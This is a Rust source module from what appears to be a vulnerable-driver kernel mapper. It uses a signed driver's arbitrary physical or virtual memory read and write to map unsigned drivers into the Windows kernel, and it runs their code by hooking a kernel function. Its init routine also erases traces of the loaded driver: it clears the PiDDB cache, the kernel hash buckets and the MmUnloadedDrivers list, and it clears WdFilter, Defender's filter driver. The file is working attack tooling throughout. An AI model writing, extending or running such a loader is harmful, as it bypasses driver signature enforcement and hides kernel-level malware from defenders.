pub mod cr3;
pub mod module;
pub mod err;
pub mod execute;
pub mod cache;

use std::ffi::CString;
use std::io::Error;
use std::ptr;
use libloading::Library;
use peload_rs::backend::LoaderBackend;
use peload_rs::err::LdrError;
use peload_rs::execute::MfsRegister;
use peload_rs::hashbrown::HashMap;
use peload_rs::Ldr;
use peload_rs::memory::MemoryProtect;
use peload_rs::memory::module::ModuleLoaded;
use peload_rs::option::{GetExportMethod, LdrOption, UseLoadedModule};
use windows_sys::Win32::Foundation::FreeLibrary;
use windows_sys::Win32::System::LibraryLoader::{LoadLibraryExA, DONT_RESOLVE_DLL_REFERENCES, GetModuleFileNameA};
use winkernl_rs::sys::POOL_TYPE;
use x86_64::{PhysAddr, VirtAddr};
use crate::driver::DeviceDriver;
use crate::DriverMap;
use err::MapErr;
use module::get_all_modules;
use crate::mapper::execute::{ExecuteMode, DLL_HOOK};
use crate::mapper::module::{get_module_from_modules, SystemModule};

pub enum TypeOfRw {
    Physical,
    Virtual,
}


#[derive(Clone)]
pub struct FuncHook {
    pub victim_func: VirtAddr,
    pub original_bytes: Vec<u8>,
    pub target_func: VirtAddr,
}


pub enum AllocType {
    Pool,
    Contiguous, // in the future
}

pub struct DrvOption<'a, T: DriverMap> {
    pub execute_mode: ExecuteMode<'a, T>,
    pub alloc_type: AllocType,
    pub free_on_drop: bool,
    pub clear_kbucket: bool,
    pub clear_mmunloaded_driver: bool,
    pub clear_wdfilter: bool,
    pub clear_piddb: bool,
}

impl<'a, T: DriverMap> Default for DrvOption<'a, T> {
    fn default() -> Self {
        Self {
            execute_mode: ExecuteMode::default(),
            alloc_type: AllocType::Pool,
            free_on_drop: true,
            clear_kbucket: true,
            clear_mmunloaded_driver: true,
            clear_piddb: true,
            clear_wdfilter: true,
        }
    }
}

pub struct VulnDriverMap<'a, T: DriverMap> {
    driver_path: String,
    driver: &'a DeviceDriver,
    mapper: T,
    loaded: Vec<SystemModule>,
    ex_alloc_pool: VirtAddr,
    free_pool: VirtAddr,
    rtl_lookup_elm_table_avl: VirtAddr,
    rtl_delete_elm_avl: VirtAddr,
    ex_acquire_resource_exclusive_lite: VirtAddr,
    ex_release_resource_lite: VirtAddr,
    lib_hook: Library,
    cr3: Option<PhysAddr>,
    option: DrvOption<'a, T>,
}

fn nt_path_to_win32(path: &str) -> String {
    if let Some(rest) = path.strip_prefix(r"\SystemRoot") {
        return format!(r"{}{}", std::env::var("SystemRoot").unwrap_or_else(|_| r"C:\Windows".into()), rest);
    }
    if let Some(rest) = path.strip_prefix(r"\??\") {
        return rest.to_string();
    }
    path.to_string()
}



pub struct LdrDriver<'a, T: DriverMap> {
    ldr: Ldr<VulnDriverMap<'a, T>>,
}

impl<'a, T: DriverMap> LdrDriver<'a, T> {
    pub fn call_entry_point(&mut self) -> Result<i32, MapErr<T::E>> {
        let entry = self.ldr.entry_point();
        let ntstatus = self.ldr.mapper_mut().execute(entry, HashMap::new())?;
        Ok(ntstatus)
    }
}

impl<'a, T: DriverMap> VulnDriverMap<'a, T> {
    pub fn cr3(&self) -> Option<PhysAddr> {
        self.cr3
    }

    fn raw_read_memory(&mut self, addr: u64, buf: &mut [u8]) -> Result<(), T::E> {
        self.mapper.read_memory(self.driver, addr, buf)
    }

    fn raw_write_memory(&mut self, addr: u64, buf: &[u8]) -> Result<(), T::E> {
        self.mapper.write_memory(self.driver, addr, buf)
    }

    pub fn vuln_read_memory(&mut self, va: VirtAddr, buf: &mut [u8]) -> Result<(), MapErr<T::E>> {
        match self.cr3 {
            Some(cr3) => {
                let phys = self.drv_virtual_to_physical(cr3, va)?;
                self.raw_read_memory(phys.as_u64(), buf).map_err(MapErr::ReadError)
            }
            None => self.raw_read_memory(va.as_u64(), buf).map_err(MapErr::ReadError)
        }
    }

    pub fn vuln_write_memory(&mut self, va: VirtAddr, buf: &[u8]) -> Result<(), MapErr<T::E>> {
        match self.cr3 {
            Some(cr3) => {
                let phys = self.drv_virtual_to_physical(cr3, va)?;
                self.raw_write_memory(phys.as_u64(), buf).map_err(MapErr::WriteError)
            }
            None => self.raw_write_memory(va.as_u64(), buf).map_err(MapErr::WriteError)
        }
    }

    pub fn get_func_addr(&self, module: &str, module_path: &str, func_name: &str) -> Result<VirtAddr, MapErr<T::E>> {
        let module = get_module_from_modules(module, &self.loaded).map_err(MapErr::ModuleNotFound)?;
        let file = std::fs::read(module_path).map_err(MapErr::ReadFileError)?;
        let pe = goblin::pe::PE::parse(&file).map_err(MapErr::ParsePeError)?;
        let exported = pe.exports.iter().find(|e| e.name.map(|p| p == func_name).unwrap_or(false)).ok_or(MapErr::ExportNotFound(func_name.into()))?;
        Ok(VirtAddr::new(exported.rva as u64 + module.img_base))
    }

    pub fn init(&mut self) -> Result<(), MapErr<T::E>> {
        self.loaded = get_all_modules().map_err(MapErr::ModuleNotFound)?;
        const MODULE_NAME: &str = "ntoskrnl.exe";
        const MODULE_PATH: &str = r"C:\Windows\System32\ntoskrnl.exe";
        self.ex_alloc_pool = self.get_func_addr(MODULE_NAME, MODULE_PATH, "ExAllocatePool")?;
        self.free_pool = self.get_func_addr(MODULE_NAME, MODULE_PATH, "ExFreePool")?;
        self.rtl_lookup_elm_table_avl = self.get_func_addr(MODULE_NAME, MODULE_PATH, "RtlLookupElementGenericTableAvl")?;
        self.rtl_delete_elm_avl = self.get_func_addr(MODULE_NAME, MODULE_PATH, "RtlDeleteElementGenericTableAvl")?;
        self.ex_acquire_resource_exclusive_lite = self.get_func_addr(MODULE_NAME, MODULE_PATH, "ExAcquireResourceExclusiveLite")?;
        self.ex_release_resource_lite = self.get_func_addr(MODULE_NAME, MODULE_PATH, "ExReleaseResourceLite")?;
        if self.option.clear_piddb {
            self.clear_piddb_cache()?;
        }
        if self.option.clear_wdfilter {
            self.clear_wdfilter_driver()?;
        }
        if self.option.clear_kbucket {
            self.clear_kernel_buckets()?;
        }
        if self.option.clear_mmunloaded_driver {
            self.clear_mm_unload_driver()?;
        }
        Ok(())
    }

    // pub fn allocate_pool(&mut self, pool_type: POOL_TYPE, num_bytes: usize) -> Result<AllocGuard<T>, MapErr<T::E>> {
    //     let base = VirtAddr::new(self.raw_allocate_pool(pool_type, num_bytes)?);
    //     Ok(AllocGuard {
    //         base, vuln_driver: self
    //     })
    // }

    pub fn new(mapper: T, driver_path: String, driver: &'a DeviceDriver, option: DrvOption<'a, T>) -> Result<Self, MapErr<T::E>> where <T as DriverMap>::E: std::fmt::Debug {
        let lib_hook = unsafe {Library::new(DLL_HOOK).map_err(MapErr::ModuleLoadError)?};
        let mut this = Self {
            driver, mapper, driver_path,
            cr3: None,
            loaded: Vec::new(),
            lib_hook,
            ex_alloc_pool: VirtAddr::zero(),
            free_pool: VirtAddr::zero(),
            rtl_lookup_elm_table_avl: VirtAddr::zero(),
            rtl_delete_elm_avl: VirtAddr::zero(),
            ex_acquire_resource_exclusive_lite: VirtAddr::zero(),
            ex_release_resource_lite: VirtAddr::zero(),
            option,
        };
        match this.mapper.type_of_rw() {
            TypeOfRw::Virtual => {},
            TypeOfRw::Physical => this.find_system_cr3_low_stub()?,
        }
        this.init()?;
       Ok(this)
    }

    pub fn get_loaded_modules(&self) -> Result<Vec<ModuleLoaded>, MapErr<T::E>> {
        Ok(self.loaded.iter().map(|m|ModuleLoaded::new(m.filename.clone(), nt_path_to_win32(&m.fullpath), m.img_base, m.size)).collect())
    }

    pub fn map_unsigned_driver(self, bytes: Vec<u8>) -> Result<LdrDriver<'a, T>, LdrError<MapErr<T::E>>> {
        let mut option = LdrOption::default();
        let fn_loaded_module = |this: &mut Self | this.get_loaded_modules();
        option.use_loaded_module = Some(UseLoadedModule::new(false, true, &fn_loaded_module, GetExportMethod::ParseExport));
        option.execute_tls_callback = false;
        option.erase_pe_header = false;
        option.load_module = None;
        option.free_on_drop = self.option.free_on_drop;
        let ldr = Ldr::new_from_static_bytes(self, bytes, None, None, &option)?;
        Ok(LdrDriver { ldr })
    }
}


impl<'a, T: DriverMap> Drop for VulnDriverMap<'a, T> {
    fn drop(&mut self) {
        let mut hook = None;
        if let ExecuteMode::Default(hf) = &mut self.option.execute_mode {
            hook = hf.take();
        }
        if let Some(hook) = hook.take() {
            match self.vuln_write_memory(hook.victim_func, &hook.original_bytes) {
                Ok(()) => {},
                Err(_) => panic!("failed to write memory : {:#x} - {:#x?}", hook.victim_func, hook.original_bytes),
            }
        }
    }
}


impl<'a, T: DriverMap> LoaderBackend for VulnDriverMap<'a, T> {
    type E = MapErr<T::E>;
    fn read_memory(&mut self, addr: u64, buf: &mut [u8]) -> Result<(), Self::E> {
        self.vuln_read_memory(VirtAddr::new(addr), buf)
    }

    fn write_memory(&mut self, addr: u64, buf: &[u8]) -> Result<(), Self::E> {
        self.vuln_write_memory(VirtAddr::new(addr), buf)
    }

    fn alloc(&mut self, size: usize, protect: MemoryProtect) -> Result<u64, Self::E> {
        let pool = match protect {
            MemoryProtect::Execute | MemoryProtect::ReadExecute | MemoryProtect::ExecuteReadWrite => POOL_TYPE::NonPagedPoolExecute,
            _ => POOL_TYPE::NonPagedPool,
        };
        let result = self.raw_allocate_pool(pool, size)?;
        Ok(result)
    }

    fn free(&mut self, addr: u64, _size: usize) -> Result<(), Self::E> {
        self.free_pool(addr)
    }
    fn resolve_sys_path(&mut self, dll_name: &str) -> Result<String, Self::E> {
        let dll_name = CString::new(dll_name).unwrap();
        unsafe {
            let module = LoadLibraryExA(dll_name.as_ptr() as _, ptr::null_mut(), DONT_RESOLVE_DLL_REFERENCES);
            if module.is_null() {
                return Err(MapErr::RawModuleLoadError(Error::last_os_error()));
            }
            let mut buffer = vec![0u8; 260];
            let len = GetModuleFileNameA(module, buffer.as_mut_ptr(), buffer.len() as u32);
            let result = if len == 0 {
                Err(MapErr::FileNameError(Error::last_os_error()))
            } else {
                buffer.truncate(len as usize);
                Ok(String::from_utf8_lossy(&buffer).into_owned())
            };
            FreeLibrary(module);
            result
        }
    }

    fn read_file(&mut self, path: &str) -> Result<Vec<u8>, Self::E> {
        std::fs::read(path).map_err(MapErr::ReadFileError)
    }

    fn execute(&mut self, addr: u64, arg: HashMap<MfsRegister, u64>) -> Result<i32, Self::E> {
        let rcx = arg.get(&MfsRegister::Rcx).cloned().unwrap_or_default();
        let rdx = arg.get(&MfsRegister::Rdx).cloned().unwrap_or_default();
        let r8 = arg.get(&MfsRegister::R8).cloned().unwrap_or_default();
        self.call_custom_handler(VirtAddr::new(addr), rcx, rdx, r8)
    }

}